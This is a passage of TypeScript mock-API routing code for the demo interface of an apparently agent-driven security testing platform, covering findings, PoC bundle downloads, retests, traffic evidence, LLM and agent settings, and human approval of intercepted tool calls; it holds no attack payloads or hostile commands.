        missing++;
        return { id, found: false, changed: false };
      }
      const from = f.report_state ?? "none";
      const changed = from !== state;
      if (changed) {
        f.report_state = state as typeof f.report_state;
        updated++;
      }
      return { id, found: true, changed, from };
    });
    return { updated, missing, results };
  }
  if (path === "/exploration/findings/asset-tree") {
    const list = mockApplyAssetScope(mockFilterFindings(q), null);
    return { nodes: mockBuildAssetTree(list), finding_total: list.length, truncated: false };
  }
  if (path === "/exploration/findings/groups") {
    const severityOrder = { critical: 4, high: 3, medium: 2, low: 1 } as const;
    const list = mockApplyAssetScope(mockFilterFindings(q), q.get("asset_scope"));

    const grouped = new Map<string, typeof list>();
    for (const finding of list) {
      const key = finding.task_id ?? "__unassigned__";
      grouped.set(key, [...(grouped.get(key) ?? []), finding]);
    }
    const groups = Array.from(grouped, ([key, items]) => {
      const owner = mockTasks.find((candidate) => candidate.id === key);
      return {
        task_id: key === "__unassigned__" ? null : key,
        task_name: owner?.name ?? "",
        task_description: owner?.description ?? items[0]?.task_description ?? "",
        task_status: owner?.status ?? "",
        count: items.length,
        critical: items.filter((finding) => finding.severity === "critical").length,
        high: items.filter((finding) => finding.severity === "high").length,
        medium: items.filter((finding) => finding.severity === "medium").length,
        low: items.filter((finding) => finding.severity === "low").length,
        last_found_at: items.reduce((latest, finding) => (finding.ts > latest ? finding.ts : latest), ""),
        max_severity: Math.max(...items.map((finding) => severityOrder[finding.severity])),
      };
    });
    groups.sort((left, right) =>
      q.get("sort") === "severity"
        ? right.max_severity - left.max_severity || right.last_found_at.localeCompare(left.last_found_at)
        : right.last_found_at.localeCompare(left.last_found_at),
    );
    const rawPage = Number(q.get("page") ?? 1);
    const rawPageSize = Number(q.get("limit") ?? 10);
    const page = Number.isFinite(rawPage) && rawPage > 0 ? Math.floor(rawPage) : 1;
    const pageSize = Number.isFinite(rawPageSize) && rawPageSize > 0 ? Math.min(100, Math.floor(rawPageSize)) : 10;
    return {
      items: groups.slice((page - 1) * pageSize, page * pageSize),
      total: groups.length,
      finding_total: list.length,
      page,
      page_size: pageSize,
    };
  }
  if (path === "/exploration/findings/retests/active" && m === "GET") {
    return {
      retests: mockRetests
        .filter((item) => ["pending", "running"].includes(item.status) && item.conversation_id != null)
        .map((item) => ({
          id: item.id,
          finding_id: D.findings[item.finding_id - 1].id,
          conversation_id: item.conversation_id,
          status: item.status,
        })),
    };
  }
  if (seg[0] === "exploration" && seg[1] === "findings" && seg[3] === "poc-bundle" && seg.length === 4 && m === "GET") {
    const finding = mockFindings.find((item) => item.id === seg[2]);
    if (!finding) throw new ApiError("finding not found", 404);
    const resp = mockBuildPoCBundleResponse(finding);
    const format = (q.get("format") ?? "json").toLowerCase();
    if (format === "python") {
      return { content: resp.repro_py, mime: "text/x-python", filename: pocDownloadFilename(finding.id, "python") };
    }
    if (format === "shell") {
      return { content: resp.repro_sh, mime: "text/x-shellscript", filename: pocDownloadFilename(finding.id, "shell") };
    }
    if (format === "zip") {
      const zipEntries: Array<{ name: string; content: string }> = [
        { name: "poc.json", content: JSON.stringify(resp.bundle, null, 2) },
      ];
      if (resp.repro_py) zipEntries.push({ name: "repro.py", content: resp.repro_py });
      if (resp.repro_sh) zipEntries.push({ name: "repro.sh", content: resp.repro_sh });
      return {
        content: mockBuildStoredZip(zipEntries),
        mime: "application/zip",
        filename: pocDownloadFilename(finding.id, "zip"),
      };
    }
    return resp;
  }
  if (
    seg[0] === "exploration" &&
    seg[1] === "findings" &&
    seg[3] === "verify-replay" &&
    seg.length === 4 &&
    m === "POST"
  ) {
    const finding = mockFindings.find((item) => item.id === seg[2]);
    if (!finding) throw new ApiError("finding not found", 404);
    const { bundle } = mockBuildPoCBundleResponse(finding);
    const summary = summarizePoCBundle(bundle);
    if (!summary.canVerifyReplay) {
      throw new ApiError("bundle has no replayable HTTP steps", 400);
    }
    if (summary.hasMutating && b.allow_mutating !== true) {
      throw new ApiError("bundle contains mutating HTTP steps; set allow_mutating=true to proceed", 400);
    }
    const rawParams =
      b.params && typeof b.params === "object" && !Array.isArray(b.params) ? (b.params as Record<string, unknown>) : {};
    for (const key of Object.keys(rawParams)) {
      if (!isValidPoCParamName(key)) {
        throw new ApiError(`invalid parameter name: ${key}`, 400);
      }
    }
    for (const param of summary.requiredParams) {
      const value = rawParams[param.name];
      if (typeof value !== "string" || !value.trim()) {
        throw new ApiError(`missing required parameter: ${param.name}`, 400);
      }
    }
    const steps: StepEvalResult[] = bundle.steps.map((step) => ({
      index: step.index,
      binding_id: step.binding_id,
      role: step.role,
      method: step.method,
      path: step.path,
      passed: false,
      weak_assertion: step.weak_assertion,
      latency_ms: 18,
      expected_status: step.expected.status_code,
      observed_status: step.expected.status_code,
      expected_content_type: step.expected.content_type_prefix,
      observed_content_type: step.expected.content_type_prefix,
      matched_markers: step.expected.body_contains,
      expected_min_bytes: step.expected.min_response_bytes,
      observed_bytes: Math.max(64, step.expected.min_response_bytes ?? 64),
      failure_reasons: ["Demo mode does not transmit real HTTP requests to external targets."],
    }));
    const result: VerifyReplayResponse = {
      finding_id: bundle.finding_id,
      verdict: "inconclusive",
      summary: "Demo mode did not send real traffic to the target; run verification against a live backend.",
      partial_traffic_sent: false,
      verified_at: new Date().toISOString(),
      duration_ms: steps.reduce((acc, s) => acc + s.latency_ms, 0),
      steps,
    };
    return result;
  }
  if (seg[0] === "exploration" && seg[1] === "findings" && seg[3] === "retests") {
    const finding = mockFindings.find((item) => item.id === seg[2]);
    if (!finding) throw new Error("finding not found");
    const findingID = D.findings.findIndex((item) => item.id === finding.id) + 1;
    if (m === "GET") return { retests: structuredClone(mockRetests.filter((item) => item.finding_id === findingID)) };
    if (m === "POST") {
      const existing = mockRetests.find(
        (item) => item.finding_id === findingID && ["pending", "running"].includes(item.status),
      );
      if (existing) return { retest: structuredClone(existing), created: false };
      const now = new Date().toISOString();
      const conversationID = mockConversations.reduce((max, item) => Math.max(max, item.id), 0) + 1;
      mockConversations.unshift({
        id: conversationID,
        agent_key: "retester",
        title: `Retest #${finding.id} · ${finding.name || finding.vulnclass}`,
        pinned: false,
        created_at: now,
        updated_at: now,
      });
      const retest: FindingRetest = {
        id: mockRetests.length + 1,
        finding_id: findingID,
        conversation_id: conversationID,
        status: "running",
        verdict: "",
        notes: String(b.notes ?? ""),
        summary: "",
        evidence: "",
        error: "",
        created_at: now,
        started_at: now,
        finished_at: null,
      };
      mockRetests.unshift(retest);
      mockRetestMessages[conversationID] = [
        {
          seq: 1,
          worker: "retester",
          ts: now,
          kind: "user",
          summary: `Please retest finding #${finding.id}`,
          detail: retest.notes,
        },
        {
          seq: 2,
          worker: "retester",
          ts: now,
          kind: "text",
          summary: "Demo retest in progress (no requests sent to the target)",
          detail: "Demo retest in progress (no requests sent to the target)",
        },
      ];
      return { retest: structuredClone(retest), created: true };
    }
  }
  if (seg[0] === "exploration" && seg[1] === "findings" && seg[3] === "deepen" && m === "POST") {
    const finding = mockFindings.find((candidate) => candidate.id === seg[2]);
    const description = String(b.description ?? "").trim();
    if (!description) throw new Error("description is required");
    if ([...description].length > 4000) throw new Error("description must be at most 4000 characters");
    if (!finding) throw new Error("finding not found");
    if (!finding.task_id || !mockTasks.some((candidate) => candidate.id === finding.task_id)) {
      throw new Error("finding origin task or node is no longer available");
    }
    return {
      task_id: finding.task_id,
      intent_id: `mock-deepen-${Date.now()}`,
      state: "open",
      queued: false,
    };
  }
  // Related traffic evidence: list / bind / edit / unbind / reorder / single message detail (in-memory in the demo).
  // seg = ["exploration","findings",<id>,"traffic", ...]
  if (seg[0] === "exploration" && seg[1] === "findings" && seg[3] === "traffic") {
    const findingID = seg[2];
    if (!mockFindings.some((item) => item.id === findingID)) throw new Error("finding not found");
    const bindings = mockTrafficBindings(findingID);
    const bumpVersion = () => {
      mockFindingTrafficVersion[findingID] = (mockFindingTrafficVersion[findingID] ?? 1) + 1;
    };

    // Single message detail: GET /traffic/{binding_id}
    if (seg.length === 5 && seg[4] !== "order" && m === "GET") {
      const binding = bindings.find((item) => item.id === seg[4]);
      if (!binding) throw new Error("evidence not found");
      const body = mockEvidenceBodies[binding.snapshot.source_traffic_id] ?? { req: "", resp: "" };
      return {
        binding: structuredClone(binding),
        request: mockEvidencePreview(body.req),
        response: mockEvidencePreview(body.resp),
      };
    }
    // Message body pagination: GET /traffic/{binding_id}/body — demo bodies are not truncated; return an empty continuation page.
    if (seg.length === 6 && seg[5] === "body" && m === "GET") {
      const binding = bindings.find((item) => item.id === seg[4]);
      if (!binding) throw new Error("evidence not found");
      const body = mockEvidenceBodies[binding.snapshot.source_traffic_id] ?? { req: "", resp: "" };
      const side = q.get("side") === "request" ? body.req : body.resp;
      return mockEvidencePreview(side);
    }
    // Bind traffic: POST /traffic
    if (seg.length === 4 && m === "POST") {
      const refs = Array.isArray(b.traffic_refs) ? (b.traffic_refs as MockBindingSeed[]) : [];
      for (const ref of refs) {
        if (!ref.traffic_id || bindings.some((item) => item.snapshot.source_traffic_id === ref.traffic_id)) continue;
        bindings.push({
          id: String(++mockBindingSeq),
          finding_id: findingID,
          snapshot_id: `snap-${ref.traffic_id}`,
          role: ref.role ?? "supporting",
          note: ref.note ?? "",
          position: bindings.length,
          created_at: new Date().toISOString(),
          snapshot: mockBuildSnapshot(ref.traffic_id),
        });
      }
      bumpVersion();
      return mockTrafficSummary(findingID);
    }
    // Reorder: PUT /traffic/order
    if (seg.length === 5 && seg[4] === "order" && m === "PUT") {
      const order = Array.isArray(b.binding_ids) ? (b.binding_ids as string[]) : [];
      bindings.sort((left, right) => order.indexOf(left.id) - order.indexOf(right.id));
      bumpVersion();
      return mockTrafficSummary(findingID);
    }
    // Edit note / unbind: PATCH|DELETE /traffic/{binding_id}
    if (seg.length === 5 && (m === "PATCH" || m === "DELETE")) {
      const index = bindings.findIndex((item) => item.id === seg[4]);
      if (index < 0) throw new Error("evidence not found");
      if (m === "DELETE") {
        bindings.splice(index, 1);
      } else {
        if (typeof b.role === "string") bindings[index].role = b.role as TrafficEvidenceRole;
        if (typeof b.note === "string") bindings[index].note = b.note;
      }
      bumpVersion();
      return mockTrafficSummary(findingID);
    }
    // List: GET /traffic
    return mockTrafficSummary(findingID);
  }
  // Single finding: GET detail / PATCH status/severity/name/class (the demo mutates the in-memory object directly).
  if (seg[0] === "exploration" && seg[1] === "findings" && seg.length === 3 && seg[2] !== "stats") {
    const f = mockFindings.find((x) => x.id === seg[2]);
    if (!f) return {};
    if (m === "PATCH") {
      if (typeof b.status === "string") f.status = b.status as typeof f.status;
      if (typeof b.report_state === "string") f.report_state = b.report_state as typeof f.report_state;
      if (typeof b.severity === "string") f.severity = b.severity as typeof f.severity;
      if (typeof b.name === "string") f.name = b.name;
      if (typeof b.vulnclass === "string") f.vulnclass = b.vulnclass;
    }
    const contextTaskId = q.get("context_task");
    const contextTask = contextTaskId ? mockTasks.find((item) => item.id === contextTaskId) : undefined;
    const inherited = !!(
      contextTask &&
      f.task_id &&
      f.task_id !== contextTask.id &&
      contextTask.source_task_ids?.includes(f.task_id)
    );
    return {
      ...f,
      finding_id: f.id,
      traffic_count: mockTrafficCount(f.id),
      ...(inherited ? { inherited: true, source_task_id: f.task_id } : {}),
    };
  }
  if (path === "/exploration/findings") {
    // finding_id=id: the real backend uses the separate table row id as the status/detail handle; the mock uses its own id instead.
    // report is only returned by the detail endpoint and stripped from lists (consistent with the backend).
    const withFid = (f: (typeof mockFindings)[number]) => ({
      ...f,
      report: undefined,
      finding_id: f.id,
      traffic_count: mockTrafficCount(f.id),
    });
    if (task) {
      const owner = mockTasks.find((item) => item.id === task);
      const sources = new Set(owner?.source_task_ids ?? []);
      return mockFindings
        .filter((f) => f.task_id === task || (!!f.task_id && sources.has(f.task_id)))
        .map((f) => ({
          ...withFid(f),
          ...(f.task_id !== task ? { inherited: true, source_task_id: f.task_id } : {}),
        }));
    }
    // Global: with page/limit → a pagination object; otherwise a bare array (dashboard).
    if (!q.has("page") && !q.has("limit")) return mockFindings.map(withFid);
    const sev = { critical: 4, high: 3, medium: 2, low: 1 } as const;
    const list = mockApplyAssetScope(mockFilterFindings(q), q.get("asset_scope"));
    list.sort((a, b) =>
      q.get("sort") === "severity"
        ? sev[b.severity] - sev[a.severity] || +new Date(b.ts) - +new Date(a.ts)
        : +new Date(b.ts) - +new Date(a.ts),
    );
    const rawPage = Number(q.get("page") ?? 1);
    const rawPageSize = Number(q.get("limit") ?? 20);
    const page = Number.isFinite(rawPage) && rawPage > 0 ? Math.floor(rawPage) : 1;
    const pageSize = Number.isFinite(rawPageSize) && rawPageSize > 0 ? Math.min(200, Math.floor(rawPageSize)) : 20;
    return {
      items: list.slice((page - 1) * pageSize, page * pageSize).map(withFid),
      total: list.length,
      page,
      page_size: pageSize,
    };
  }
  if (path === "/exploration/intents") {
    if (q.has("page")) {
      const before = Number(q.get("before") ?? 0);
      const limit = Math.max(1, Number(q.get("limit") ?? 300));
      let list = mockIntents;
      if (before > 0) list = list.filter((intent) => Number(intent.id.replace(/\D/g, "") || intent.id) < before);
      return { items: list.slice(0, limit), has_more: list.length > limit };
    }
    return mockIntents;
  }
  if (path === "/exploration/tokens") {
    const selectedTask = task ? mockTasks.find((item) => item.id === task) : undefined;
    return {
      workers: D.tokenWorkers,
      sessions: D.tokenSessions,
      total: selectedTask?.tokens ?? D.tokenTotal,
    };
  }
  if (path === "/exploration/agents") return mockWorkingAgents(task);
  if (path === "/llm/answered") {
    const session = q.get("session") ?? "";
    if (!session) throw new ApiError("missing session", 400);
    if (session === "planner") return { model: "claude-opus-5-6" };
    return { model: /^(conv-|main|worker-i)/.test(session) ? D.mockWorkerModel : "" };
  }
  if (path === "/exploration/graph") return D.explorationGraph;
  // Broadcast board: same semantics as the backend /exploration/nodes — paginated by creation order (ts + id in the mock),
  // also returning the edges involved on this page plus the nodes at the other ends.
  if (path === "/exploration/nodes") {
    const all = D.explorationGraph.nodes;
    const kinds = new Set((q.get("kind") ?? "").split(",").filter(Boolean));
    const states = new Set((q.get("state") ?? "").split(",").filter(Boolean));
    const blocked = new Set(D.blockers.map((item) => item.id));
    const needle = (q.get("q") ?? "").trim().toLowerCase();
    const asc = q.get("order") === "asc";
    const page = Math.max(1, Number(q.get("page") ?? 1));
    const size = Math.min(200, Math.max(1, Number(q.get("size") ?? 20)));
    const rank = (id: string) => all.findIndex((n) => n.id === id);
    const matched = all
      .filter((n) => kinds.size === 0 || kinds.has(n.type) || (kinds.has("blocker") && blocked.has(n.id)))
      .filter((n) => states.size === 0 || states.has(n.state))
      .filter(
        (n) =>
          !needle ||
          // Matching content / source / node id is enough (the id accepts the "#41" form).
          `${n.payload ?? ""} ${n.origin} ${n.id}`.toLowerCase().includes(needle.replace(/^#/, "")),
      )
      .sort((a, b) => {
        const d = Date.parse(a.ts) - Date.parse(b.ts) || rank(a.id) - rank(b.id);
        return asc ? d : -d;
      });
    const items = matched.slice((page - 1) * size, page * size);
    const onPage = new Set(items.map((n) => n.id));
    const edges = D.explorationGraph.edges.filter((e) => onPage.has(e.src) || onPage.has(e.dst));
    const refs: Record<string, (typeof all)[number]> = {};
    for (const e of edges) {
      for (const id of [e.src, e.dst]) {
        if (onPage.has(id) || refs[id]) continue;
        const node = all.find((n) => n.id === id);
        if (node) refs[id] = node;
      }
    }
    // Also return the assets anchored by this page's nodes (including neighbors) for the expansion view.
    const assets: Record<string, ReturnType<typeof D.nodeAssetsFor>> = {};
    for (const id of new Set([...onPage, ...Object.keys(refs)])) {
      const anchored = D.nodeAssetsFor(id);
      if (anchored.length > 0) assets[id] = anchored;
    }
    return { items, total: matched.length, page, size, edges, refs, assets };
  }
  if (path === "/exploration/activity" && seg.length === 2) {
    const since = Number(q.get("since") ?? 0);
    const limit = Math.max(1, Number(q.get("limit") ?? 300));
    const items =
      q.get("latest") === "1"
        ? [...mockActivity].sort((a, b) => a.seq - b.seq).slice(-limit)
        : mockActivity.filter((item) => item.seq > since).slice(0, limit);
    return { items, cursor: items.length ? items[items.length - 1].seq : since };
  }
  if (seg[0] === "exploration" && seg[1] === "activity" && seg.length === 3) {
    const a = mockActivity.find((x) => x.seq === Number(seg[2]));
    return { detail: a?.detail ?? a?.summary ?? "" };
  }
  if (path === "/tokens/daily") return D.dailyTokens;
  if (path === "/tokens/conversations") return D.convTokens;

  // ── traffic / audit / settings ──
  if (path === "/audit") return D.audit;
  if (path === "/traffic" && m === "DELETE") return { deleted: 0 };
  if (path === "/traffic/hosts" && m === "DELETE") return { deleted: (b.hosts as unknown[])?.length ?? 0 };
  if (path === "/traffic/hosts") return { hosts: D.trafficHosts };
  if (path === "/traffic") {
    const taskId = q.get("task_id");
    if (!taskId) return D.traffic;
    const exchanges = (D.traffic.exchanges ?? []).filter((exchange) => exchange.task_id === taskId);
    const page = Math.max(0, Number(q.get("page")) || 0);
    const size = Math.max(1, Number(q.get("size")) || 100);
    return {
      ...D.traffic,
      total: exchanges.length,
      page,
      size,
      exchanges: exchanges.slice(page * size, (page + 1) * size),
    };
  }
  if (path === "/traffic/exchange") return D.trafficStreamDetails[q.get("id") ?? ""] ?? D.trafficDetail;
  if (path === "/traffic/stream") {
    const direction = (q.get("direction") ?? "").trim().toLowerCase();
    if (direction && direction !== "c2s" && direction !== "s2c") throw new Error("invalid stream direction");
    const items = (D.trafficStreamMessages[q.get("exchange") ?? ""] ?? []).filter(
      (message) => !direction || message.direction === direction || message.direction === "meta",
    );
    const offset = Math.max(0, Number(q.get("offset")) || 0);
    const requestedLimit = Number(q.get("limit"));
    const limit = requestedLimit > 0 ? Math.min(200, requestedLimit) : 50;
    return {
      items: items.slice(offset, offset + limit),
      total: items.length,
      message_total: items.filter((message) => message.direction !== "meta").length,
    };
  }
  if (path === "/settings/dnslog" && m === "GET") return { enabled: false, server: "", domain: "", token_set: false };
  if (path === "/settings/dnslog" && m === "PUT")
    return { enabled: b.enabled, server: b.server, domain: b.domain, token_set: Boolean(b.token) };
  if (path === "/settings/dnslog/test" && m === "POST") return { ok: true };
  if (path === "/settings/ssrf-verification" && m === "GET") return { url: ssrfVerificationURL };
  if (path === "/settings/ssrf-verification" && m === "PUT") {
    ssrfVerificationURL = String(b.url ?? "");
    return { url: ssrfVerificationURL };
  }
  if (path === "/settings" && m === "GET") return mockSettings();
  if (path === "/settings" && m === "PUT") return mockSettings(b);
  if (path === "/settings/web-search/test") return { ok: true, count: 5, backend: D.settings.web_search_backend };
  if (path === "/settings/global-proxy/test") return { ok: true, latency_ms: 120, ip: "203.0.113.7" };
  if (seg[0] === "proxy-pool") return mockProxyPool(m, seg, b);
  if (path === "/settings/python/detect") return { python_interpreter: "/usr/bin/python3" };
  if (path === "/chat")
    return {
      reply:
        "(demo) I have injected this suggestion as a high-priority intent; the work agent will execute it as soon as possible.",
      mode: "hint",
    };
  if (path === "/gc") return { removed: 0 };

  // ── Tool execution history ──
  if (path === "/commands" && m === "GET") return { commands: D.commandRecords, total: D.commandRecords.length };
  if (path === "/commands/stats" && m === "GET") {
    const tally = new Map<string, { tool: string; total: number; errors: number }>();
    for (const c of D.commandRecords) {
      const tool = c.tool || "-";
      const s = tally.get(tool) ?? { tool, total: 0, errors: 0 };
      s.total++;
      if (c.is_error) s.errors++;
      tally.set(tool, s);
    }
    return { stats: [...tally.values()].sort((a, b) => b.total - a.total || a.tool.localeCompare(b.tool)) };
  }

  // ── LLM ──
  if (path === "/llm/records" && m === "GET") return { records: mockLLMRecords, total: mockLLMRecords.length };
  if (path === "/llm/records" && m === "DELETE") return { deleted: 0 };
  if (path === "/llm/records/tasks") {
    const counts = new Map<string, number>();
    for (const record of mockLLMRecords) {
      if (record.task_id) counts.set(record.task_id, (counts.get(record.task_id) ?? 0) + 1);
    }
    return { tasks: [...counts].map(([task_id, count]) => ({ task_id, count })) };
  }
  if (seg[0] === "llm" && seg[1] === "records" && seg.length === 3 && m === "GET") {
    return D.llmRecordDetail(Number(seg[2]), mockLLMRecords);
  }
  if (path === "/llm" && m === "GET") return D.llmConfig;
  if (path === "/llm" && m === "POST") return { ok: true };
  if (path === "/llm/profiles" && m === "GET") {
    const profiles = D.llmProfiles.map((p) => ({
      ...p,
      request_timeout_seconds: mockProfileTimeouts.get(Number(p.id)),
    }));
    return { profiles };
  }
  if (m === "POST" && (path === "/llm/test" || path === "/llm/profiles")) {
    const testing = path === "/llm/test";
    const profileId = Number(testing ? b.profile_id : b.id);
    const seconds = b.request_timeout_seconds ?? mockProfileTimeouts.get(profileId) ?? 0;
    const request_timeout_seconds = Math.min(86400, Math.max(-1, Math.trunc(Number(seconds))));
    if (testing) {
      const stored = D.llmProfiles.find((p) => Number(p.id) === profileId);
      const model = String(b.model ?? stored?.model ?? "claude-opus-4-8");
      return { ok: true, latency_ms: 128, model, reply: "OK", request_timeout_seconds };
    }
    const id = profileId || Math.max(0, ...mockProfileTimeouts.keys()) + 1;
    mockProfileTimeouts.set(id, request_timeout_seconds);
    return { id, request_timeout_seconds, active_profile_reload: "applied" };
  }
  if (path === "/llm/profiles/active") return { ok: true, active_profile_reload: "applied" };
  if (path === "/llm/profiles/reload" && m === "POST") return { active_profile_reload: "applied" };
  if (path === "/llm/pool" && m === "GET") return D.llmPool;
  if (path === "/llm/pool/reset")
    return { ...D.llmPool, chain: D.llmPool.chain.map((c) => ({ ...c, state: "ok", fails: 0, cooldown_secs: 0 })) };
  if (seg[0] === "llm" && seg[1] === "profiles" && seg.length === 3 && m === "DELETE")
    return { deleted: Number(seg[2]) };

  // ── agents ──
  if (path === "/agents" && m === "GET") return { agents: D.agents };
  if (path === "/agents" && m === "POST")
    return {
      id: "9",
      key: String(b.key ?? "custom"),
      name: String(b.name ?? ""),
      role: "custom",
      builtin: false,
      enabled: true,
    };
  if (seg[0] === "agents" && seg.length === 2 && m === "GET") return D.agentDetail(seg[1]);
  if (seg[0] === "agents" && seg[2] === "triggers" && m === "GET") return { triggers: [] };
  if (seg[0] === "agents" && seg[2] === "prompts") return { versions: D.agentDetail(seg[1]).versions };
  if (seg[0] === "agents" && seg[2] === "variables") return { variables: D.agentDetail(seg[1]).variables };
  if (seg[0] === "agents" && seg[2] === "prompt" && seg[3] === "preview")
    return { rendered: String(b.template ?? "").replace(/\{\{\.(\w+)\}\}/g, "«$1»") };
  if (seg[0] === "agents" && seg[2] === "visibility" && m === "GET") return D.agentDetail(seg[1]).visibility;

  // ── conversations ──
  if (path === "/conversations" && m === "GET") {
    sortMockConversations();
    return {
      conversations: structuredClone(
        mockConversations.map((conversation) => ({
          ...conversation,
          running: mockRetests.some(
            (item) => item.conversation_id === conversation.id && ["pending", "running"].includes(item.status),
          ),
        })),
      ),
    };
  }
  if (path === "/conversations" && m === "POST") {
    const now = new Date().toISOString();
    const title = String(b.title ?? "").trim() || "New conversation";
    const conversation: Conversation = {
      id: mockConversations.reduce((max, item) => Math.max(max, item.id), 0) + 1,
      agent_key: String(b.agent_key ?? "mainagent"),
      title,
      llm_profile_id: typeof b.llm_profile_id === "number" ? b.llm_profile_id : undefined,
      pinned: false,
      created_at: now,
      updated_at: now,
    };
    mockConversations.unshift(conversation);
    return structuredClone(conversation);
  }
  if (seg[0] === "conversations" && seg.length === 2 && m === "PATCH") {
    const conversation = mockConversations.find((item) => item.id === Number(seg[1]));
    if (!conversation) return {};
    if (typeof b.title === "string") conversation.title = b.title.trim();
    if (typeof b.pinned === "boolean") {
      conversation.pinned = b.pinned;
      conversation.pinned_at = b.pinned ? (conversation.pinned_at ?? new Date().toISOString()) : null;
    }
    conversation.updated_at = new Date().toISOString();
    sortMockConversations();
    return structuredClone(conversation);
  }
  if (seg[0] === "conversations" && seg.length === 2 && m === "DELETE") {
    const id = Number(seg[1]);
    stopMockRetest(id);
    const index = mockConversations.findIndex((item) => item.id === id);
    if (index >= 0) mockConversations.splice(index, 1);
    for (const retest of mockRetests) if (retest.conversation_id === id) retest.conversation_id = null;
    return { deleted: id };
  }
  if (path === "/conversations/delete/batch" && m === "POST") {
    const ids = Array.isArray(b.ids)
      ? [...new Set(b.ids.map(Number).filter((id) => Number.isInteger(id) && id > 0))]
      : [];
    const items = ids.map((id) => {
      const index = mockConversations.findIndex((item) => item.id === id);
      if (index < 0) return { id, ok: false, error: "conversation not found" };
      mockConversations.splice(index, 1);
      stopMockRetest(id);
      for (const retest of mockRetests) if (retest.conversation_id === id) retest.conversation_id = null;
      return { id, ok: true };
    });
    return { items };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && seg.length === 3 && m === "GET") {
    const items = mockRetestMessages[Number(seg[1])] ?? D.conversationMessages[Number(seg[1])] ?? [];
    const running = mockRetests.some(
      (item) => item.conversation_id === Number(seg[1]) && ["pending", "running"].includes(item.status),
    );
    return { items, cursor: items.length ? items[items.length - 1].seq : 0, running };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && seg.length === 4) {
    const msgs = mockRetestMessages[Number(seg[1])] ?? D.conversationMessages[Number(seg[1])] ?? [];
    const a = msgs.find((x) => x.seq === Number(seg[3]));
    return { detail: a?.detail ?? a?.summary ?? "" };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && m === "POST") return { status: "ok" };
  if (seg[0] === "conversations" && seg[2] === "stop") {
    stopMockRetest(Number(seg[1]));
    return { status: "stopped" };
  }

  // ── tools ──
  if (path === "/tools" && m === "GET") return { tools: D.tools };
  if (path === "/tools/custom" && m === "POST") return { key: String(b.key ?? "custom-tool") };
  if (path === "/tools/custom/test") return { output: "(demo) Sample tool execution output.", is_error: false };

  // ── mcp ──
  if (path === "/mcp" && m === "GET") return { servers: D.mcpServers };
  if (path === "/mcp" && m === "POST") return { id: 3 };
  if (seg[0] === "mcp" && seg[2] === "tools") return { tools: D.mcpToolsById[Number(seg[1])] ?? [] };
  if (seg[0] === "mcp" && seg[2] === "refresh") return { tools: D.mcpToolsById[Number(seg[1])] ?? [] };
  if (seg[0] === "mcp" && seg.length === 2 && m === "DELETE") return { deleted: Number(seg[1]) };

  // ── scopesentry (demo: not configured) ──
  if (path === "/sync/scopesentry/status")
    return { exists: false, configured: false, enabled: false, reachable: false, tools: [] };
  if (path === "/sync/scopesentry/projects") return { projects: [], tag: {} };
  if (path === "/sync/scopesentry/tasks") return { tasks: [] };
  if (path === "/sync/scopesentry/sync") return { synced: {}, companies: null, warnings: null, errors: null };

  // ── skills ──
  if (path === "/skills" && m === "GET")
    return { skills: D.skills.map((skill) => ({ ...skill, files: mockSkillFileList(skill.name) })) };
  if (path === "/skills/missing") return { missing: D.missingSkills };
  if (seg[0] === "skills" && seg[2] === "usage") return { calls: D.skillCalls };
  if (path === "/skills" && m === "POST") return { name: String(b.name ?? "new-skill") };
  if (seg[0] === "skills" && (seg[2] === "files" || seg[2] === "dirs")) return mockSkillPath(m, seg, b);

  // ── visibility ──
  if (seg[0] === "visibility" && m === "GET") return { agents: [] };

  // ── intercept ──
  if (path === "/intercept/rules" && m === "GET") return { rules: D.interceptRules };
  if (seg[0] === "intercept" && seg[1] === "rules" && seg[3] === "toggle")
    return { ok: true, enabled: b.enabled ?? true };
  if (path === "/intercept/pending/count" && m === "GET")
    return { count: mockInterceptHistory.filter((r) => r.status === "pending").length };
  if (path === "/intercept/pending" && m === "GET")
    return { pending: mockInterceptHistory.filter((r) => r.status === "pending") };
  if (seg[0] === "intercept" && seg[1] === "pending" && seg[3] === "decide") {
    const id = Number(seg[2]);
    const row = mockInterceptHistory.find((r) => r.id === id) ?? mockInterceptPending.find((r) => r.id === id);
    if (row?.status !== "pending") throw new Error("approval already processed or not found; refresh the records");
    if (b.decision !== "allowed" && b.decision !== "denied") throw new Error("invalid approval action");
    row.status = b.decision;
    row.decided_at = new Date().toISOString();
    const detail = mockInterceptDetails[id];
    if (detail) {
      detail.effective_action = b.decision === "allowed" ? "allow" : "deny";
      detail.decision_reason = b.decision === "allowed" ? "Manually allowed" : "Manually denied";
      detail.execution_status = b.decision === "allowed" ? "unknown" : "not_executed";
      detail.output = b.decision === "allowed" ? "Demo mode did not execute the tool." : "";
    }
    if (b.allow_egress && b.decision === "allowed") {
      if (row.decision_source === "target" && row.task_id) return { ok: true, egress_granted: ["app.example.com"] };
      return { ok: true, egress_granted: [] };
    }
    return { ok: true };
  }
  if (seg[0] === "intercept" && seg[1] === "history" && seg.length === 3) {
    const row = mockInterceptHistory.find((r) => r.id === Number(seg[2]));
    if (!row) throw new Error("approval record not found");
    return { ...row, audit: mockInterceptDetails[row.id] ?? null };
  }
  if (seg[0] === "intercept" && seg[1] === "pending" && seg.length === 3 && m === "GET")
    return mockInterceptPending.find((p) => p.id === Number(seg[2])) ?? null;
  if (path === "/intercept/history" || (seg[0] === "intercept" && seg[1] === "task")) {
    const status = q.get("status") || "";
    const decisionSource = q.get("decision_source") || "";
    if (status && !["pending", "allowed", "denied", "timeout"].includes(status))
      throw new Error("invalid approval status");
    if (decisionSource && !["model", "rule", "target", "unknown"].includes(decisionSource))
      throw new Error("invalid decision source");
    const decidedBy = q.get("decided_by") || "";
    if (decidedBy && !["human", "rule", "model", "system", "turbo", "automatic"].includes(decidedBy))
      throw new Error("invalid decided_by");
    const filtered = mockInterceptHistory.filter((row) => {
      const source =
        row.decision_source || (row.rule_id ? "rule" : row.reason?.startsWith("[model]") ? "model" : "unknown");
      return (
        (seg[1] !== "task" || row.task_id === decodeURIComponent(seg[2])) &&
        (!status || row.status === status) &&
        (!decisionSource || source === decisionSource) &&
        (!decidedBy || row.decided_by === decidedBy)
      );
    });
    if (!q.has("page") && !q.has("size") && !status && !decisionSource && !decidedBy)
      return { items: filtered, total: filtered.length };
    const page = Math.max(1, Number(q.get("page")) || 1);
    const size = Math.min(100, Math.max(1, Number(q.get("size")) || 20));
    const offset = (page - 1) * size;
    return {
      items: filtered.slice(offset, offset + size),
      total: filtered.length,
      page,
      page_size: size,
    };
